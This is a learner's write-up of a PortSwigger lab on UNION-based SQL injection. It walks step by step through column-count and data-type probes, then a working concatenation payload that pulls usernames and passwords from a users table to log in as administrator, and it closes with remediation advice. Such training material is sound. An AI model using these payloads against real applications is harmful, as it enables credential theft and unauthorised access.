# Lab 10: SQL Injection UNION Attack — Retrieving Multiple Values in a Single Column

## Lab Information

| Field | Details |
|---|---|
| Platform | PortSwigger Web Security Academy |
| Vulnerability | SQL Injection |
| Difficulty | Practitioner |
| Attack Technique | UNION-based SQL Injection |
| Tool | Burp Suite Community Edition |
| Database Table | `users` |
| Database Columns | `username`, `password` |
| Lab Status | Solved |
| Lab URL | [SQL injection UNION attack, retrieving multiple values in a single column](https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column) |

---

## 1. Objective

The objective was to exploit a SQL injection vulnerability in the product category filter to retrieve multiple values from the `users` table and display them through a single text-compatible column.

The ultimate goal was to retrieve the administrator's username and password, then authenticate as the administrator.

## 2. Vulnerability Concept

A UNION-based SQL injection vulnerability occurs when an application incorporates user-controlled input into a SQL query without proper validation or parameterisation.

The SQL `UNION` operator allows an attacker to append the results of another `SELECT` query to the original query.

For a UNION attack to work:

1. Both SELECT statements must return the same number of columns.
2. Corresponding columns must have compatible data types.

An important challenge arises when the original query has only one column capable of displaying text. In that situation, multiple values can be combined into a single string using SQL string concatenation.

## 3. Initial Observation

The vulnerable parameter was:

```http
GET /filter?category=Pets
```

I used Burp Suite to intercept the request, send it to Repeater, and modify the category parameter.

The lab provided the following database information:

- Table: `users`
- Columns: `username` and `password`

The task was to retrieve both values through a single text-compatible column.

## 4. Methodology and Testing

### Step 1: Determine the Number of Columns

I first tested whether the original query returned two columns.

**Payload:**

```sql
Pets' UNION SELECT NULL,NULL--
```

**HTTP Response:**

```http
HTTP/2 200 OK
```

**Observation:**

The request returned HTTP 200, indicating that the UNION query was accepted with two columns.

**Conclusion:**

The original query returns two columns.

### Step 2: Identify the Text-Compatible Column

Next, I tested each column individually to identify which one could display text.

**Test 1 — First column:**

```sql
Pets' UNION SELECT 'abc',NULL--
```

**HTTP Response:**

```http
HTTP/2 500 Internal Server Error
```

**Observation:**

The first column did not accept the supplied string value.

**Test 2 — Second column:**

```sql
Pets' UNION SELECT NULL,'abc'--
```

**HTTP Response:**

```http
HTTP/2 200 OK
```

**Observation:**

The second column successfully accepted and displayed the string.

**Conclusion:**

| Column | Test Value | HTTP Status | Result |
|---|---|---|---|
| First | `'abc'` | 500 | Not compatible with the supplied text |
| Second | `'abc'` | 200 | Text-compatible |

The second column was therefore selected for retrieving the database information.

### Step 3: Attempt to Retrieve Username and Password Separately

Since the lab identified the `users` table and its two columns, I initially attempted to retrieve both values directly.

**Payload:**

```sql
Pets' UNION SELECT username,password FROM users--
```

**HTTP Response:**

```http
HTTP/2 500 Internal Server Error
```

**Observation:**

The request failed because the first output column could not accept the username value as a compatible data type.

This demonstrated why knowing the number of columns alone is insufficient. Their data types must also be compatible.

### Step 4: Retrieve Multiple Values Through One Column

To overcome the data-type incompatibility, I combined the username and password into one string using SQL concatenation.

**Successful Payload:**

```sql
Pets' UNION SELECT NULL,username || '~' || password FROM users--
```

**HTTP Response:**

```http
HTTP/2 200 OK
```

**Extracted Response Evidence:**

```text
administrator~[REDACTED]
```

**Explanation of the Payload:**

| SQL Component | Purpose |
|---|---|
| `NULL` | Supplies a value for the first column without introducing a conflicting text value |
| `username` | Retrieves the username from the users table |
| `||` | SQL string concatenation operator |
| `'~'` | Separator between the username and password |
| `password` | Retrieves the password from the users table |
| `FROM users` | Specifies the source table |

The concatenation operation:

```sql
username || '~' || password
```

combines the two database values into one string.

The resulting string is returned through the second column, which was confirmed to accept text.

This allowed both values to be retrieved despite the first column's data-type restriction.

## 5. Authentication and Verification

After retrieving the administrator's credentials, I navigated to the application's login page and authenticated using the extracted administrator credentials.

The browser displayed:

```text
Congratulations, you solved the lab!
```

**Final Status: SOLVED**

## 6. Lessons Learned

This lab reinforced several important concepts:

1. **Column count matters:** A UNION query must return the same number of columns as the original query.
2. **Data-type compatibility matters:** Matching the number of columns does not guarantee that the UNION query will execute successfully.
3. **HTTP errors provide useful indicators:** The difference between HTTP 200 and HTTP 500 helped identify which column accepted text.
4. **String concatenation is useful:** Multiple database values can be combined into one output column.
5. **SQL dialects differ:** The `||` concatenation operator is supported by databases such as PostgreSQL and Oracle. Other database systems may use different syntax.
6. **Authentication impact:** SQL injection can expose credentials and potentially lead to unauthorised account access.

## 7. Security Impact

If this vulnerability existed in a production application, an attacker could potentially:

- Retrieve sensitive information from other database tables.
- Extract usernames and password hashes or other stored credential material.
- Expose confidential user information.
- Compromise privileged accounts if usable credentials are disclosed.
- Gain unauthorised access to application functionality.

The actual impact depends on database permissions, application privileges, password storage practices, and the scope of the injection vulnerability.

## 8. Recommended Remediation

Developers should implement the following security controls:

### A. Use Parameterised Queries

Avoid directly concatenating user-controlled input into SQL statements.

Use prepared statements and parameterised queries.

### B. Validate User Input

Validate category parameters against an expected set of permitted values.

### C. Apply Least-Privilege Database Permissions

The application's database account should only have access to the tables and operations required by the application.

### D. Protect Authentication Credentials

Passwords should be stored using an appropriate password-hashing algorithm with unique salts, rather than plaintext or reversible encryption.

### E. Handle Database Errors Securely

Do not expose detailed database errors to application users. Log diagnostic information securely on the server.

## 9. Evidence and References

**Evidence collected:**

- UNION query confirming two columns.
- First-column text compatibility test returning HTTP 500.
- Second-column text compatibility test returning HTTP 200.
- Failed attempt to retrieve username and password separately.
- Successful concatenation payload.
- Redacted administrator credential extraction evidence.
- Browser confirmation showing successful lab completion.

**Official References:**

- [PortSwigger — SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger — UNION Attacks](https://portswigger.net/web-security/sql-injection/union-attacks)
- [PortSwigger — Retrieving Multiple Values in a Single Column](https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column)

---

## 10. Final Takeaway

The key lesson from this lab is that when a UNION-based SQL injection has only one text-compatible output column, multiple database values can be concatenated into a single string and retrieved through that column.

**Technique demonstrated:**

```sql
username || '~' || password
```

**Lab Result:** Successfully completed.

**Portfolio:** PortSwigger SQL Injection — Lab 10.
